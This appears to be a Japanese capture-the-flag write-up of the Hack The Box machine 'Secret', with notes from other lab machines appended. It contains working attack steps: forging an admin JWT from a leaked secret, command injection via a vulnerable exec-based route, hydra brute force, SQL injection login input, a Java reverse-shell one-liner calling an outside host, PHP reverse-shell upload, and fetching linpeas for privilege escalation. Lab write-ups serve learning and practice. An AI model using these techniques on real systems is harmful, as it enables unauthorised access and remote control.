# Machine - Secret

- EASY
- Linux



## port scan

#ポート80 は #httpd 
#ポート22 
#ポート3000 #Node.js
```text
lqq(kali?kali)-[~/htb/secret]
mq$ nmap -sV -sC -Pn  secret.htb
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2022-01-23 00:13 EST
Nmap scan report for secret.htb (10.10.11.120)
Host is up (0.17s latency).
Not shown: 997 closed ports
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 97:af:61:44:10:89:b9:53:f0:80:3f:d7:19:b1:e2:9c (RSA)
|   256 95:ed:65:8d:cd:08:2b:55:dd:17:51:31:1e:3e:18:12 (ECDSA)
|_  256 33:7b:c1:71:d3:33:0f:92:4e:83:5a:1f:52:02:93:5e (ED25519)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: DUMB Docs
3000/tcp open  http    Node.js (Express middleware)
|_http-title: DUMB Docs
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 42.66 seconds
```

## Enumulation


```text
lqq(kali?kali)-[~/htb/secret]
mq$ gobuster dir -u http://secret.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://secret.htb
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Timeout:                 10s
===============================================================
2022/01/23 00:14:34 Starting gobuster in directory enumeration mode
===============================================================
/download             (Status: 301) [Size: 183] [--> /download/]
/docs                 (Status: 200) [Size: 20720]
/assets               (Status: 301) [Size: 179] [--> /assets/]
/api                  (Status: 200) [Size: 93]
/Docs                 (Status: 200) [Size: 20720]



```

## Access

WEBサイトは、APIのドキュメントページのようだ。

サンプルのソースコードをダウンロードできる。

ドキュメントを見て、アカウントの登録APIを試してみると、作れた。

```text
curl  -X POST -H 'Content-Type: application/json'  http://secret.htb:3000/api/user/register  -d '{"name": "yamada","email": "yamada@dasith.works","password": "yamada"}'
```

ログインするとJWT(Json Web Token)も得られた。
```text
lqq(kali? kali)-[~/htb/secret]
mq$ curl  -X POST -H 'Content-Type: application/json'  http://secret.htb:3000/api/user/login  -d '{"email": "yamada@dasith.works","password": "yamada"}'
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoieWFtYWRhIiwiZW1haWwiOiJ5YW1hZGFAZGFzaXRoLndvcmtzIiwiaWF0IjoxNjQyOTE5NDI1fQ.GQiYkInO-uKkX6Zgap4t9DuoBxu1DJzuG9KRyN67dBc
```

normalユーザーの情報があられた。
```text
lqq(kali? kali)-[~/htb/secret]
mq$ curl  -X GET -H 'Content-Type: application/json' -H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoieWFtYWRhIiwiZW1haWwiOiJ5YW1hZGFAZGFzaXRoLndvcmtzIiwiaWF0IjoxNjQyOTE5NDI1fQ.GQiYkInO-uKkX6Zgap4t9DuoBxu1DJzuG9KRyN67dBc'  http://secret.htb:3000/api/priv
{"role":{"role":"you are normal user","desc":"yamada"}}
```


### adminでログイン

```local-web/routes/private.js```にて、
theadminという名前のユーザーを管理者と認識する実装となっていることが分かった。

theadminはすでに登録済み、ただしパスワードはわからないという状況だが、
JWTのログイン名だけを変更するだけでログインできるのでは？

[JWTのデバッグサイト](https://jwt.io/)に、先ほど作ったアカウントのJWTを入力してみる。

![[assets/Pasted image 20220123163917.png]]

このJWTでイケるかと思いきやNGとなった。

```text
$ curl  -X GET -H 'Content-Type: application/json' -H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InlhbWFkYUBkYXNpdGgud29ya3MiLCJpYXQiOjE2NDI5MTk0MjV9.9bSXRjdaB54DYpjA1T87ts7vCqwiDi41PycuG1-BFDY'  http://secret.htb:3000/api/priv
Invalid Token
```

.envファイルに```TOKEN_SECRET=secret```とある。
Gitのlogを見てみると、怪しいログがある。
```text
commit 67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78
Author: dasithsv <dasithsv@gmail.com>
Date:   Fri Sep 3 11:30:17 2021 +0530

    removed .env for security reasons
```

diffを見てみると、Tokenが記載されていた。
```text
-TOKEN_SECRET = gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE
+TOKEN_SECRET = secret
```

上記Tokenを含めたJWTを作る。

![[assets/Pasted image 20220123164336.png]]

作ったJWTで試してみると、認証を通すことができた。
```text
$ curl  -X GET -H 'Content-Type: application/json' \
-H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InlhbWFkYUBkYXNpdGgud29ya3MiLCJpYXQiOjE2NDI5MTk0MjV9.GkxnF5HsyfiSXvL_XoqQ0_fg5AAB7EuzGuFPKrkQ6n0' \
http://secret.htb:3000/api/priv

{"creds":{"role":"admin","username":"theadmin","desc":"welcome back admin"}}                                         
```

### shell実行

```/log```というAPIがあり、fileの中身を出力できそう。

```javascript
//private.js
router.get('/logs', verifytoken, (req, res) => {
    const file = req.query.file;
    const userinfo = { name: req.user }
    const name = userinfo.name.name;

    if (name == 'theadmin'){
        const getLogs = `git log --oneline ${file}`;
        exec(getLogs, (err , output) =>{
            if(err){
                res.status(500).send(err);
                return
            }
            res.json(output);
        })
    }
    else{
        res.json({
            role: {
                role: "you are normal user",
                desc: userinfo.name.name
            }
        })
    }
})
```

curl  -X GET -H 'Content-Type: application/json' \
-H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InlhbWFkYUBkYXNpdGgud29ya3MiLCJpYXQiOjE2NDI5MTk0MjV9.GkxnF5HsyfiSXvL_XoqQ0_fg5AAB7EuzGuFPKrkQ6n0' \
http://secret.htb:3000/api/logs?file=hoge.txt;id







### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試す。

```text
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。